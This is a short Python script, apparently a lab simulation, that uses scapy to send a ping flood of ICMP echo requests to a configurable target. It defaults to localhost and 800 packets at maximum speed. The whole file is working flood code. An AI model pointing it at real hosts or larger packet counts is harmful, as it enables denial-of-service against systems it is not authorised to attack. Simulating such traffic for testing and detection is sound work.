"""
DDoS Simulation: ICMP Flood Attack (Ping Flood)
Sends a large volume of ICMP Echo Request packets
"""
from scapy.all import IP, ICMP, send
import time

def icmp_flood(target_ip="127.0.0.1", packet_count=800, rate=0):
    """
    Simulate an ICMP flood attack (ping flood)
    
    Args:
        target_ip: Target IP address
        packet_count: Number of packets to send
        rate: Inter-packet delay (0 = maximum speed)
    """
    print(f"[*] Starting ICMP Flood Attack (Ping Flood)")
    print(f"[*] Target: {target_ip}")
    print(f"[*] Packets: {packet_count}")
    print(f"[*] Rate: {'Maximum' if rate == 0 else f'{rate}s delay'}")
    
    start_time = time.time()
    
    # Create ICMP Echo Request packet
    pkt = IP(dst=target_ip)/ICMP()
    
    # Send packets
    send(pkt, count=packet_count, inter=rate, verbose=0)
    
    elapsed = time.time() - start_time
    print(f"[✓] ICMP Flood completed in {elapsed:.2f} seconds")
    print(f"[✓] Rate: {packet_count/elapsed:.0f} packets/second")

if __name__ == "__main__":
    icmp_flood()
